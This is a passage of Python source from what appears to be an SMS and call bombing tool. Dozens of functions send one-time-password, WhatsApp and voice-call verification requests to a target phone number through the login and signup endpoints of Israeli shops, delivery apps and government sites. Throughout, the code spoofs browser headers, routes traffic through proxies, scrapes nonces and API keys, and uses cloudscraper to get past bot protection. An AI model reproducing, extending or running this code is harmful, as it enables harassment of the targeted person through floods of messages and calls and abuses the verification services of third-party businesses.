        'content-type': 'application/json',
        'dnt': '1',
        'origin': 'https://yochananof.co.il',
        'referer': 'https://yochananof.co.il/',
        'sec-ch-ua': '"Chromium";v="122", "Not(A:Brand";v="24", "Microsoft Edge";v="122"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.0.0',
        'x-magento-cache-id': cache_id
    }
    
    payload = {
        "operationName": "SendGenericOtp",
        "variables": {"phone": phone_number},
        "query": "mutation SendGenericOtp($phone: String!) {\n  sendGenericLoyaltyOtp(phone: $phone) {\n    error\n    success\n    nextSendAllowedAt\n    __typename\n  }\n}"
    }
    
    try:
        response = requests.post(url, json=payload, headers=headers, timeout=1, verify=False, proxies=proxies)
        return response
    except:
        return None

def send_sms_shlish(phone_number, proxies):
    """API: https://shlish.co.il/ - Google Cloud Function OTP"""
    url = 'https://us-central1-shlish-friends.cloudfunctions.net/anonymousCall'
    
    # Format phone number with +972
    digits = re.sub('\\D', '', str(phone_number))
    if digits.startswith('0'):
        digits = digits[1:]
    if not digits.startswith('972'):
        formatted_phone = f'+972{digits}'
    else:
        formatted_phone = f'+{digits}'
    
    payload = {
        "data": {
            "type": "authWithCode",
            "data": {
                "phone": formatted_phone
            }
        }
    }
    
    headers = {
        'authority': 'us-central1-shlish-friends.cloudfunctions.net',
        'accept': '*/*',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/json',
        'dnt': '1',
        'origin': 'https://shlish.co.il',
        'referer': 'https://shlish.co.il/',
        'sec-ch-ua': '"Chromium";v="122", "Not(A:Brand";v="24", "Microsoft Edge";v="122"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'cross-site',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.0.0'
    }
    
    try:
        response = requests.post(url, json=payload, headers=headers, timeout=1, verify=False, proxies=proxies)
        return response
    except:
        return None

def send_sms_shlish_whatsapp(phone_number, proxies):
    """API: https://shlish.co.il/ - WhatsApp OTP via Shlish"""
    url = 'https://us-central1-shlish-friends.cloudfunctions.net/anonymousCall'
    
    digits = re.sub('\\D', '', str(phone_number))
    if digits.startswith('0'):
        digits = digits[1:]
    if not digits.startswith('972'):
        formatted_phone = f'+972{digits}'
    else:
        formatted_phone = f'+{digits}'
    
    payload = {
        "data": {
            "type": "authWithCode",
            "channel": "whatsapp",
            "data": {
                "phone": formatted_phone
            }
        }
    }
    
    headers = {
        'authority': 'us-central1-shlish-friends.cloudfunctions.net',
        'accept': '*/*',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/json',
        'dnt': '1',
        'origin': 'https://shlish.co.il',
        'referer': 'https://shlish.co.il/',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.0.0'
    }
    
    try:
        response = requests.post(url, json=payload, headers=headers, timeout=1, verify=False, proxies=proxies)
        return response
    except:
        return None

def _get_wecar_nonce(proxies=None):
    """Fetch fresh nonce from WeCar financing form."""
    try:
        resp = requests.get('https://wecar.co.il/mimuncheck/',
                           headers={'User-Agent': generate_user_agent()}, timeout=1, verify=False, proxies=proxies)
        match = re.search(r'"nonce":"([a-f0-9]+)"', resp.text)
        if match:
            return match.group(1)
    except:
        pass
    return 'a1be45726e'

def _send_wecar(phone_number, contact_method, proxies):
    """Submit WeCar financing form with specified contact method."""
    url = 'https://wecar.co.il/wp-admin/admin-ajax.php'
    nonce = _get_wecar_nonce(proxies)
    data = {
        'action': 'submit_json',
        'post_id': '1177',
        'form_id': 'd8d90ff',
        'nonce': nonce,
        'form_fields[4455687]': 'User',
        'form_fields[field_b394219]': phone_number,
        'form_fields[4468789]': '30',
        'form_fields[email]': 'support@wecar.co.il',
        'form_fields[field_a8cea15]': contact_method,
        'referer_title': 'בדיקת מימון מהירה WeCar',
        'queried_id': '1177',
    }
    headers = {'User-Agent': generate_user_agent(), 'Accept': '*/*', 'Content-Type': 'application/x-www-form-urlencoded',
               'Referer': 'https://wecar.co.il/mimuncheck/', 'X-Requested-With': 'XMLHttpRequest'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=1, verify=False, proxies=proxies)
    except:
        return None

def send_call_wecar(phone_number, proxies):
    """WeCar - send phone call OTP via financing form."""
    return _send_wecar(phone_number, 'בשיחת טלפון', proxies)

def send_sms_wecar_whatsapp(phone_number, proxies):
    """WeCar - send WhatsApp message via financing form."""
    return _send_wecar(phone_number, 'בהתכבות בוואטסאפ', proxies)

def send_sms_urbanica(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.urbanica-wh.com', proxies)

def send_sms_nine_west(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.nine-west.co.il', proxies)

def send_sms_myofer(phone_number, proxies):
    return fire_request('POST', 'https://server.myofer.co.il/api/sendAuthSms', json_data={'phoneNumber': phone_number}, proxies=proxies)

def send_sms_globes(phone_number, proxies):
    return fire_request('POST', 'https://www.globes.co.il/news/login-2022/ajax_handler.ashx?get-value-type', data={'value': phone_number, 'value_type': ''}, referer='https://www.globes.co.il/', proxies=proxies)

def send_sms_hoodies(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.hoodies.co.il', proxies)

def send_sms_intima(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.intima-il.co.il', proxies)

def send_sms_speedo(phone_number, proxies):
    return fire_request('POST', 'https://speedo.co.il/wp-admin/admin-ajax.php', data={'mobile_number': phone_number, 'OtpType': 'sms', 'action': 'send_otp'}, proxies=proxies)

def send_sms_electra(phone_number, proxies):
    return fire_request('POST', 'https://www.electra-consumer.co.il/api/auth/otp/send', json_data={'phone': phone_number}, proxies=proxies)

def send_sms_bonita(phone_number, proxies):
    return fire_request('POST', 'https://bonitademas.co.il/apps/imapi-customer', json_data={'action': 'login', 'otpBy': 'sms', 'otpValue': phone_number}, referer='https://bonitademas.co.il/', proxies=proxies)

def send_sms_femina(phone_number, proxies):
    return fire_request('POST', 'https://femina.co.il/apps/feminaapp/auth/send-code', json_data={'phone': phone_number}, referer='https://femina.co.il/account/login', proxies=proxies)

def send_sms_urbanica_alt1(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.urbanica-wh.com', proxies, login_type='register')

def send_sms_urbanica_alt2(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.urbanica-wh.com', proxies, login_type='forgot_password')

def send_sms_crazyline(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.crazyline.com', proxies)

def send_sms_joedelek(phone_number, proxies):
    return fire_request('GET', f'https://www.joedelek.co.il/loginpage?action=joegetcode&phone={phone_number}', referer='https://www.joedelek.co.il/', proxies=proxies)

def send_sms_kikocosmetics(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.kikocosmetics.co.il', proxies)

def send_sms_victoriassecret(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.victoriassecret.co.il', proxies)

def send_sms_steimatzky(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.steimatzky.co.il', proxies)

def send_sms_urbanica_4(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.urbanica-wh.com', proxies, login_type='sms_verification')

def send_sms_dutyfree(phone_number, proxies):
    payload = {'operationName': 'SendOtpCode', 'variables': {'value': phone_number}, 'query': 'mutation SendOtpCode($value: String) {\n  sendOtpCode(input: {mobile: $value}) {\n    result\n    message\n    __typename\n  }\n}'}
    return fire_request('POST', 'https://www.dutyfree.co.il/graphql', json_data=payload, referer='https://www.dutyfree.co.il/', proxies=proxies)

def send_sms_electra_air(phone_number, proxies):
    return fire_request('POST', 'https://www.electra-air.co.il/wp-admin/admin-ajax.php', data={'action': 'send_otp_sms', 'phone': phone_number}, referer='https://www.electra-air.co.il/', proxies=proxies)

def send_sms_gomobile(phone_number, proxies):
    return fire_request('POST', 'https://api.gomobile.co.il/api/login', json_data={'phone': phone_number, 'type': 'sms'}, proxies=proxies)

def send_sms_loveme(phone_number, proxies):
    url = 'https://m.loveme.co.il/Registration/SendCellularToken'
    payload = {'cellularNumber': f'972{phone_number[1:]}'}
    return fire_request('POST', url, json_data=payload, referer='https://m.loveme.co.il/he', proxies=proxies)

def send_sms_ronenchen_new(phone_number, proxies):
    url = 'https://api.dreamax.co.il/rest/send_otp'
    payload = {'phone': phone_number, 'token': _fetch_ronenchen_otp_token(proxies)}
    return fire_request('POST', url, json_data=payload, referer='https://ronenchen.co.il/', proxies=proxies)

def send_sms_ronenchen(phone_number, proxies):
    return fire_request('POST', 'https://www.ronenchen.co.il/wp-admin/admin-ajax.php', data={'action': 'datalogics_login_sms', 'phone': phone_number}, referer='https://www.ronenchen.co.il/', proxies=proxies)

def send_sms_noyhasade_new(phone_number, proxies):
    return fire_request('POST', 'https://api.noyhasade.co.il/api/login?origin=web', json_data={'phone': phone_number, 'email': False, 'ip': '88.214.55.132'}, referer='https://noyhasade.co.il/', proxies=proxies)

def send_sms_carwiz(phone_number, proxies):
    return fire_request('POST', 'https://api.date.carwiz.co.il/api/data/otp/sms', json_data={'phone': phone_number}, proxies=proxies)

def send_sms_10bis(phone_number, proxies):
    timestamp = int(time.time() * 1000)
    url = f'https://www.10bis.co.il/NextApi/GetActivationTokenAndSendActivationCodeToUser?culture=he-IL&uiCulture=en&timestamp={timestamp}&cellPhone={phone_number}&email=user%40example.com'
    return fire_request('GET', url, referer='https://www.10bis.co.il/', proxies=proxies)

def send_sms_cottonet(phone_number, proxies):
    url = 'https://cottonet.co.il/wp-admin/admin-ajax.php'
    data = {'action': 'send_sms_otp', 'phone': phone_number}
    return fire_request('POST', url, data=data, referer='https://cottonet.co.il/', proxies=proxies)

def send_sms_zipnet(phone_number, proxies):
    page_url = 'https://zipnet.co.il/'
    url = 'https://zipnet.co.il/wp-admin/admin-ajax.php'
    nonce = _fetch_wordpress_nonce(page_url, proxies) or '2428ad17ac'
    data = {'action': 'send_otp', 'mobile_number': phone_number, 'nonce': nonce}
    return fire_request('POST', url, data=data, referer=page_url, proxies=proxies)

def send_sms_coverai_exists(phone_number, proxies):
    email = f'{uuid.uuid4().hex[:8]}@gmail.com'
    email_path = quote(email, safe='')
    url = f'https://my.coverai.co.il/prsnl/user/exists/{phone_number}/{email_path}/login'
    return fire_request('GET', url, referer='https://my.coverai.co.il/', proxies=proxies)

def send_sms_coverai_otp(phone_number, proxies):
    email = f'{uuid.uuid4().hex[:8]}@gmail.com'
    email_path = quote(email, safe='')
    url = f'https://my.coverai.co.il/prsnl/sms/otp2/{phone_number}/{email_path}/login'
    return fire_request('GET', url, referer='https://my.coverai.co.il/', proxies=proxies)

def send_sms_coverai_marketing(phone_number, proxies):
    url = 'https://my.coverai.co.il/prsnl/marketing-report/google-analytics/login'
    timestamp = datetime.now(timezone.utc).isoformat(timespec='milliseconds')
    payload = {'eventName': 'reg_otp_sent_0', 'clientId': '2130395005.1782217320', 'mobile': phone_number, 'params': json.dumps({'timestamp': timestamp})}
    return fire_request('POST', url, json_data=payload, referer='https://my.coverai.co.il/', proxies=proxies)

def send_sms_shekem_df(phone_number, proxies):
    url = 'https://shekem-df.co.il/login/init/phone'
    data = {'phone': phone_number}
    return fire_request('POST', url, json_data=data, referer='https://shekem-df.co.il/', proxies=proxies)

def send_sms_histadrut_new(phone_number, proxies):
    referer = 'https://signup.histadrut.org.il/'
    headers = {'User-Agent': generate_user_agent(), 'Accept': 'application/json, text/plain, */*', 'Content-Type': 'application/json', 'Origin': 'https://signup.histadrut.org.il', 'Referer': referer, 'x-api-key': _fetch_histadrut_api_key(proxies)}
    return requests.post('https://api-endpoints.histadrut.org.il/signup/send_code', headers=headers, json={'phone': phone_number}, timeout=1, verify=False, proxies=proxies)

def _send_freshuk_auth(phone_number, proxies, auth_method=None):
    url = 'https://client-il.rexail.com/client/apply-for-authentication'
    referer = 'https://www.freshuk.co.il/'
    payload = {'cellPhone': phone_number}
    if auth_method:
        payload['selectedAuthenticationMethod'] = auth_method
    headers = {'User-Agent': generate_user_agent(), 'Accept': 'application/json, text/plain, */*', 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8', 'Content-Type': 'application/json', 'Origin': 'https://www.freshuk.co.il', 'Referer': referer, 'device-id': f'web-{uuid.uuid4().hex}'}
    return requests.post(url, headers=headers, json=payload, timeout=1, verify=False, proxies=proxies)

def send_sms_freshuk(phone_number, proxies):
    return _send_freshuk_auth(phone_number, proxies)

def send_sms_freshuk_whatsapp(phone_number, proxies):
    return _send_freshuk_auth(phone_number, proxies, 'WHATSAPP')

def send_call_freshuk(phone_number, proxies):
    return _send_freshuk_auth(phone_number, proxies, 'CALL')

def send_sms_freetv(phone_number, proxies):
    url = 'https://middleware.freetv.tv/api/v1/send-verification-sms'
    payload = {'msisdn': phone_number}
    return fire_request('POST', url, json_data=payload, referer='https://freetv.tv/sign-up/1/2', proxies=proxies)

def send_sms_keyz(phone_number, proxies):
    url = 'https://keyz.ai/carlisting/api/auth/cognito/start'
    payload = {'phoneNumber': f'+972{phone_number[1:]}'}
    return fire_request('POST', url, json_data=payload, referer='https://keyz.ai/', proxies=proxies)

def send_sms_storyonline_new(phone_number, proxies):
    url = 'https://story.magicetl.com/public/shopify/apps/otp-login/step-one'
    payload = {'phone': phone_number}
    return fire_request('POST', url, json_data=payload, referer='https://storyonline.co.il/', proxies=proxies)

def _format_zygo_phone(phone_number: str) -> str:
    digits = re.sub('\\D', '', phone_number or '')
    if digits.startswith('972') and len(digits) >= 12:
        digits = '0' + digits[3:]
    if digits.startswith('0') and len(digits) == 10:
        return f'+972{digits[1:]}'
    return phone_number

def _send_zygo_token(phone_number, channel: str, proxies):
    url = 'https://api.zygo.co.il/v2/auth/create-verify-token'
    payload = {'phone': _format_zygo_phone(phone_number), 'channel': channel}
    return fire_request('POST', url, json_data=payload, referer='https://www.zygo.co.il/', proxies=proxies)

def send_sms_zygo(phone_number, proxies):
    return _send_zygo_token(phone_number, 'sms', proxies)

def send_sms_zygo_whatsapp(phone_number, proxies):
    return _send_zygo_token(phone_number, 'whatsapp', proxies)

def _format_govisit_phone(phone_number):
    digits = re.sub('\\D', '', str(phone_number))
    if digits.startswith('972'):
        digits = digits[3:]
    if digits.startswith('0'):
        digits = digits[1:]
    return f'+972{digits}'

_GOVISIT_TRACE_ID = None
_GOVISIT_TRACE_TIMESTAMP = 0
_GOVISIT_TRACE_LOCK = threading.Lock()
_GOVISIT_TRACE_TTL = 10

_thread_local = threading.local()

def _get_govisit_scraper():
    if not hasattr(_thread_local, 'scraper'):
        _thread_local.scraper = cloudscraper.create_scraper()
    return _thread_local.scraper

def _govisit_xcid():
    return str(uuid.uuid4())

def _govisit_headers():
    return {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36', 'Accept': '*/*', 'Content-Type': 'application/json', 'Origin': 'https://govisit.gov.il', 'Referer': 'https://govisit.gov.il/he/app/auth/login', 'Accept-Language': 'he-IL,he;q=0.9,en-US;q=0.8,en;q=0.7', 'sec-ch-ua': '"Chromium";v="152", "Google Chrome";v="152", "Not_A Brand";v="99"', 'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"', 'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors', 'sec-fetch-site': 'same-origin', 'language': 'he', 'hostedinpersonalzone': 'false', 'priority': 'u=1, i'}

def _govisit_get_trace_id():
    global _GOVISIT_TRACE_ID, _GOVISIT_TRACE_TIMESTAMP
    now = time.time()
    if _GOVISIT_TRACE_ID and (now - _GOVISIT_TRACE_TIMESTAMP) < _GOVISIT_TRACE_TTL:
        return _GOVISIT_TRACE_ID
    with _GOVISIT_TRACE_LOCK:
        now = time.time()
        if _GOVISIT_TRACE_ID and (now - _GOVISIT_TRACE_TIMESTAMP) < _GOVISIT_TRACE_TTL:
            return _GOVISIT_TRACE_ID
        try:
            scraper = _get_govisit_scraper()
            resp = scraper.get('https://govisit.gov.il/API/SignUpAPI/api/signUp/authentication',
                              headers=_govisit_headers(), timeout=1)
            new_trace = resp.headers.get('Trace-Id') or resp.headers.get('trace-id')
            if new_trace:
                _GOVISIT_TRACE_ID = new_trace
                _GOVISIT_TRACE_TIMESTAMP = now
        except Exception:
            pass
        return _GOVISIT_TRACE_ID

def _send_govisit(phone_number, comunication_type_id, proxies):
    trace_id = _govisit_get_trace_id()
    headers = _govisit_headers()
    if trace_id:
        headers['Trace-Id'] = trace_id
    headers['X-Correlation-Id'] = _govisit_xcid()
    payload = {'Address': _format_govisit_phone(phone_number), 'ComunicationTypeId': comunication_type_id}
    scraper = _get_govisit_scraper()
    try:
        resp = scraper.post('https://govisit.gov.il/API/SignUpAPI/api/signUp/sign-up',
                           json=payload, headers=headers, timeout=1, proxies=proxies)
        return resp
    except Exception:
        return None

def send_sms_govisit(phone_number, proxies):
    return _send_govisit(phone_number, 1, proxies)

def send_call_govisit(phone_number, proxies):
    return _send_govisit(phone_number, 2, proxies)

def send_sms_pink_biz(phone_number, proxies):
    url = 'https://biz.pinkapp.co.il/office/ajax/login/otp.php'
    data = {'phone': phone_number, 'action': 'sendOtp'}
    return fire_request('POST', url, data=data, referer='https://biz.pinkapp.co.il/', proxies=proxies)

def send_sms_ace(phone_number, proxies):
    login_url = 'https://www.ace.co.il/customer/account/login'
    api_url = 'https://www.ace.co.il/login/prelogin/stepone'
    ua = generate_user_agent()
    session = requests.Session()
    page = session.get(login_url, headers={'User-Agent': ua, 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8'}, timeout=1, verify=False, proxies=proxies)
    match = _MAGENTO_FORM_KEY_RE.search(page.text)
    if not match:
        return page
    form_key = match.group(1)
    session.cookies.set('form_key', form_key, domain='www.ace.co.il', path='/')
    payload = [{'name': 'form_key', 'value': form_key}, {'name': 'newaut', 'value': '1'}, {'name': 'phone', 'value': phone_number}, {'name': 'addintinalInfo', 'value': None}, {'name': 'form_key', 'value': form_key}]
    headers = {'User-Agent': ua, 'Accept': 'application/json, text/javascript, */*; q=0.01', 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8', 'Content-Type': 'application/json', 'Origin': 'https://www.ace.co.il', 'Referer': login_url, 'X-Requested-With': 'XMLHttpRequest'}
    return session.post(api_url, headers=headers, json=payload, timeout=1, verify=False, proxies=proxies)

def send_sms_castro(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.castro.com', proxies)

def send_sms_emanuel(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.emanuelonline.com', page_url='https://www.emanuelonline.com/customer/account/login/', proxies=proxies)

def send_sms_nautica(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.nautica.co.il', page_url='https://www.nautica.co.il/customer/account/login/', proxies=proxies)

def send_sms_gali(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.gali.co.il', page_url='https://www.gali.co.il/customer/account/login/', proxies=proxies)

def send_sms_papaya(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.papaya.co.il', page_url='https://www.papaya.co.il/customer/account/login/', proxies=proxies)

def send_sms_emporium(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.emporium.co.il', page_url='https://www.emporium.co.il/customer/account/login/', proxies=proxies)

def send_sms_golf_kids(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.golfkids.co.il', page_url='https://www.golfkids.co.il/customer/account/login/', proxies=proxies)

def send_sms_noizz(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.noizz.co.il', page_url='https://www.noizz.co.il/customer/account/login/', proxies=proxies)

def send_sms_golf_co(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.golfco.co.il', page_url='https://www.golfco.co.il/customer/account/login/', proxies=proxies)

def send_sms_delta(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.delta.co.il', page_url='https://www.delta.co.il/customer/account/login/', proxies=proxies)

def send_sms_sacara(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.sacara.co.il', page_url='https://www.sacara.co.il/customer/account/login/', proxies=proxies)

def send_sms_golbary(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.golbary.co.il', page_url='https://www.golbary.co.il/customer/account/login/', proxies=proxies)

def send_sms_aldo(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.aldoshoes.co.il', page_url='https://www.aldoshoes.co.il/customer/account/login/', proxies=proxies)

def send_sms_stepin(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.stepin.co.il', page_url='https://www.stepin.co.il/customer/account/login/', proxies=proxies)

def send_sms_timberland(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.timberland.co.il', page_url='https://www.timberland.co.il/customer/account/login/', proxies=proxies)

def send_sms_lee_cooper(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.leecooper-shop.co.il', page_url='https://www.leecooper-shop.co.il/customer/account/login/', proxies=proxies)

def send_sms_carolina_lemke(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.carolinalemke.com', page_url='https://www.carolinalemke.com/customer/account/login/', proxies=proxies)

def send_sms_yves_rocher(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.yves-rocher.co.il', page_url='https://www.yves-rocher.co.il/customer/account/login/', proxies=proxies)

def send_sms_naot(phone_number, proxies):
    return fire_request('POST', 'https://www.tevanaot.co.il/apps/api/otp/request', json_data={'phoneNumber': phone_number}, referer='https://www.tevanaot.co.il/', proxies=proxies)

def send_sms_housemen(phone_number, proxies):
    page_url = 'https://housemen.co.il/'
    nonce = _fetch_wordpress_nonce(page_url, proxies)
    data = {'action': 'simply-check-member-cellphone', 'cellphone': phone_number}
    if nonce:
        data['nonce'] = nonce
    return fire_request('POST', 'https://housemen.co.il/wp-admin/admin-ajax.php', data=data, referer=page_url, proxies=proxies)

_MISHLOHA_SCRAPER = cloudscraper.create_scraper()

def _send_mishloha(phone_number, is_calling: bool, proxies):
    session_id = str(uuid.uuid4())
    req_uuid = str(uuid.uuid4())
    api_key = _fetch_mishloha_api_key(proxies)
    url = f'https://webapi.mishloha.co.il/api/profile/sendSmsVerificationCodeByPhoneNumber?uuid={req_uuid}&apiKey={api_key}&sessionID={session_id}&culture=he&apiVersion=2'
    digits = re.sub('\\D', '', str(phone_number))
    if digits.startswith('972'):
        formatted_phone = '0' + digits[3:]
    elif digits.startswith('0'):
        formatted_phone = digits
    else:
        formatted_phone = '0' + digits
    payload = {'phoneNumber': formatted_phone, 'sourceFrom': 'AuthJS', 'sessionID': session_id}
    if is_calling:
        payload['isCalling'] = True
    headers = {'User-Agent': generate_user_agent(), 'Accept': 'application/json, text/plain, */*; q=0.01', 'Content-Type': 'application/json', 'Origin': 'https://www.mishloha.co.il', 'Referer': 'https://www.mishloha.co.il/', 'X-Requested-With': 'XMLHttpRequest'}
    scraper = cloudscraper.create_scraper() if proxies else _MISHLOHA_SCRAPER
    return scraper.post(url, json=payload, headers=headers, timeout=1, proxies=proxies)

def send_sms_mishloha(phone_number, proxies):
    return _send_mishloha(phone_number, False, proxies)

def send_call_mishloha(phone_number, proxies):
    return _send_mishloha(phone_number, True, proxies)

def send_sms_rebar(phone_number, proxies):
    payload = {'mobilePhone': phone_number}
    return fire_request('POST', 'https://api.rebar.co.il/api/account/generateVerificationCode', json_data=payload, referer='https://rebar.co.il/recards/?step=userDetails', proxies=proxies)

def send_sms_american_eagle(phone_number, proxies):
    return fire_request('GET', f'https://www.ae.com/api/sms/otp?phone={phone_number}', proxies=proxies)

def send_sms_sapporo(phone_number, proxies):
    return fire_request('GET', f'https://www.sapporo.co.il/api/otp?phone={phone_number}', proxies=proxies)

def send_sms_pink(phone_number, proxies):
    return fire_request('GET', f'https://pinkshop.co.il/api/otp?phone={phone_number}', proxies=proxies)

def send_sms_jr_duty_free(phone_number, proxies):
    return fire_request('GET', f'https://www.jrdutyfree.co.il/api/otp?phone={phone_number}', proxies=proxies)

def send_sms_yochananof(phone_number, proxies):
    return fire_request('GET', f'https://yochananof.co.il/api/otp?phone={phone_number}', proxies=proxies)

def send_sms_hamal(phone_number, proxies):
    return fire_request('GET', f'https://hamal.co.il/api/otp?phone={phone_number}', proxies=proxies)

def send_sms_myoffer(phone_number, proxies):
    return fire_request('GET', f'https://myoffer.co.il/api/otp?phone={phone_number}', proxies=proxies)

def send_sms_cotton(phone_number, proxies):
    return fire_request('GET', f'https://cotton.co.il/api/otp?phone={phone_number}', proxies=proxies)

def send_sms_myorder(phone_number, proxies):
    return fire_request('GET', f'https://myorder.co.il/api/otp?phone={phone_number}', proxies=proxies)

def send_sms_kashcash(phone_number, proxies):
    return fire_request('GET', f'https://kashcash.co.il/api/otp?phone={phone_number}', proxies=proxies)

def send_sms_care(phone_number, proxies):
    referer = _CARE_PAGE_URL
    ajax_url = 'https://we.care.co.il/wp-admin/admin-ajax.php'
    ua = generate_user_agent()
    session = requests.Session()
    page = session.get(referer, headers={'User-Agent': ua, 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8'}, timeout=1, verify=False, proxies=proxies)
    maspik_key = _CARE_MASPIK_FALLBACK
    elementor_nonce = None
    if page.ok:
        maspik = _MASPIK_SPAM_KEY_RE.search(page.text)
        if maspik:
            maspik_key = maspik.group(1)
        nonce = _ELEMENTOR_NONCE_RE.search(page.text)
        if nonce:
            elementor_nonce = nonce.group(1)
    fields = [('post_id', '351178'), ('form_id', '7079d8dd'), ('referer_title', 'glasses calc - tor4u - Care'), ('queried_id', '351178'), ('form_fields[name]', _CARE_FORM_NAME), ('form_fields[phone]', phone_number), ('form_fields[email]', _CARE_FORM_EMAIL), ('form_fields[accept]', 'on'), ('form_fields[age]', '25'), ('form_fields[question_1]', 'לראייה מרחוק'), ('form_fields[question_2]', '11 ומעלה'), ('form_fields[kupa]', 'מכבי'), ('form_fields[utm_source]', 'website'), ('form_fields[utm_term]', ''), ('form_fields[utm_campaign]', ''), ('form_fields[utm_medium]', ''), ('form_fields[fbclid]', ''), ('form_fields[gclid]', ''), ('form_fields[refid]', 'website'), ('form_fields[adv_channel_name]', ''), ('full-name-maspik-hp', ''), ('maspik_spam_key', maspik_key)]
    if elementor_nonce:
        fields.insert(0, ('_elementor_pro_forms_nonce', elementor_nonce))
    boundary = f'----WebKitFormBoundary{uuid.uuid4().hex}'
    headers = {'User-Agent': ua, 'Accept': '*/*', 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8', 'Content-Type': f'multipart/form-data; boundary={boundary}', 'Origin': 'https://we.care.co.il', 'Referer': referer}
    data = ''.join((f'--{boundary}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{value}\r\n' for name, value in fields)) + f'--{boundary}--\r\n'
    return session.post(ajax_url, headers=headers, data=data.encode('utf-8'), timeout=1, verify=False, proxies=proxies)

def send_sms_americanlaser(phone_number, proxies):
    url = f'https://www.americanlaser.co.il/wp-json/calc/v1/send-sms?phone={phone_number}'
    return fire_request('GET', url, referer='https://www.americanlaser.co.il/calc/', proxies=proxies)

def send_sms_himami(phone_number, proxies):
    page_url = 'https://www.hi-mami.com/auth'
    ua = generate_user_agent()
    session = requests.Session()
    session.get(page_url, headers={'User-Agent': ua, 'Accept-Language': 'he-IL,he;q=0.9,en-US;q=0.8,en;q=0.7'}, timeout=1, verify=False, proxies=proxies)
    headers = {'User-Agent': ua, 'Accept': 'application/json, text/plain, */*', 'Content-Type': 'application/json', 'Origin': 'https://www.hi-mami.com', 'Referer': page_url, 'Accept-Language': 'he-IL,he;q=0.9,en-US;q=0.8,en;q=0.7'}
    return session.post('https://api.hi-mami.com/auth/otp/request', json={'phoneNumber': phone_number}, headers=headers, timeout=1, verify=False, proxies=proxies)

def send_sms_golda(phone_number, proxies):
    page_url = 'https://goldaglida.delivapp.com/home'
    ua = generate_user_agent()
    session = requests.Session()
    session.get(page_url, headers={'User-Agent': ua, 'Accept-Language': 'he-IL,he;q=0.9,en-US;q=0.8,en;q=0.7'}, timeout=1, verify=False, proxies=proxies)
    headers = {'User-Agent': ua, 'Accept': 'application/json, text/plain, */*', 'Content-Type': 'application/json', 'Origin': 'https://goldaglida.delivapp.com', 'Referer': page_url, 'Accept-Language': 'he-IL,he;q=0.9,en-US;q=0.8,en;q=0.7'}
    payload = {'PhoneNumber': f'+972{phone_number[1:]}'}
    return session.post('https://api.delivapp.com/auth/api/social/phone', json=payload, headers=headers, timeout=1, verify=False, proxies=proxies)

def send_sms_candid(phone_number, proxies):
    return fire_request('POST', 'https://www.candid.co.il/otp-req', data={'action': 'phone-submit', 'user_login': '1', 'redirect': '/', 'v': phone_number}, referer='https://www.candid.co.il/login', proxies=proxies)

def send_sms_papajohns(phone_number, proxies):
    return fire_request('POST', 'https://www.papajohns.co.il/_a/aff_otp_auth', data={'phone': phone_number}, referer='https://www.papajohns.co.il/', proxies=proxies)

_WESURE_SCRAPER = cloudscraper.create_scraper()

def _send_wesure(phone_number, request_id, proxies):
    url = 'https://b2c.we-sure.co.il/NCP/services/idmServices/sendOTP'
